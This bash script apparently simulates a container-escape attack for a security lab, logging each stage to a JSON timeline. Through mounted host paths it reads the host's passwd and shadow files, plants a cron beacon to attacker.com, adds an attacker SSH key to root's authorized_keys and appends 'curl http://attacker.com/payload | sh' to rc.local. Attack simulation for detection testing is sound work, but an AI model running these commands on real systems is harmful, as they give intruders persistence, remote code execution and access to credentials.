#!/bin/bash
#
# Scenario 3: Container Escape - Attack
# Simulates container compromise and host escape
#

set -euo pipefail

TARGET="${TARGET:-localhost}"
TIMELINE_FILE="${SCENARIO_RUN_DIR}/attack_timeline.json"

echo "[]" > "$TIMELINE_FILE"

log_attack() {
    local stage="$1"
    local description="$2"
    echo "[ATTACK] $description"

    python3 -c "
import json
timeline = json.load(open('$TIMELINE_FILE'))
timeline.append({
    'timestamp': '$(date -u +"%Y-%m-%dT%H:%M:%SZ")',
    'epoch': $(date +%s),
    'stage': '$stage',
    'description': '$description'
})
json.dump(timeline, open('$TIMELINE_FILE', 'w'), indent=2)
" 2>/dev/null || true
}

log_attack "start" "Beginning container escape attack"

# Stage 1: WordPress exploitation simulation
log_attack "initial_access" "Scanning WordPress for vulnerabilities"
curl -s http://$TARGET:8080/ >/dev/null 2>&1 || true
sleep 2

# Get WordPress container ID
CONTAINER_ID=$(docker ps | grep wordpress | grep -v mysql | awk '{print $1}')

if [[ -z "$CONTAINER_ID" ]]; then
    echo "[ATTACK] ERROR: WordPress container not found"
    exit 1
fi

# Stage 2: Execute commands in container (simulating RCE)
log_attack "execution" "Executing commands in compromised container"
docker exec $CONTAINER_ID whoami >/dev/null 2>&1 || true
sleep 1

docker exec $CONTAINER_ID id >/dev/null 2>&1 || true
sleep 1

# Stage 3: Discover host mounts
log_attack "privilege_escalation" "Discovering host filesystem mounts"
docker exec $CONTAINER_ID ls -la /host_etc >/dev/null 2>&1 || true
sleep 2

docker exec $CONTAINER_ID ls -la /host_var >/dev/null 2>&1 || true
sleep 2

# Stage 4: Read sensitive host files
log_attack "privilege_escalation" "Reading sensitive host files from container"
docker exec $CONTAINER_ID cat /host_etc/passwd >/dev/null 2>&1 || true
sleep 1

docker exec $CONTAINER_ID cat /host_etc/shadow >/dev/null 2>&1 || true
sleep 1

# Stage 5: Attempt to modify host cron
log_attack "persistence" "Attempting to modify host cron from container"
docker exec $CONTAINER_ID sh -c "echo '*/5 * * * * curl http://attacker.com/beacon' >> /host_etc/cron.d/evil" >/dev/null 2>&1 || true
sleep 2

# Stage 6: Attempt to write SSH key
log_attack "persistence" "Attempting to write SSH authorized_keys on host"
docker exec $CONTAINER_ID sh -c "mkdir -p /host_var/root/.ssh" >/dev/null 2>&1 || true
docker exec $CONTAINER_ID sh -c "echo 'ssh-rsa AAAAB3... attacker@evil' >> /host_var/root/.ssh/authorized_keys" >/dev/null 2>&1 || true
sleep 2

# Stage 7: Attempt to modify startup scripts
log_attack "persistence" "Attempting to modify host startup scripts"
docker exec $CONTAINER_ID sh -c "echo 'curl http://attacker.com/payload | sh' >> /host_etc/rc.local" >/dev/null 2>&1 || true
sleep 2

log_attack "complete" "Container escape attack complete"

echo "[ATTACK] Timeline saved to: $TIMELINE_FILE"
exit 0
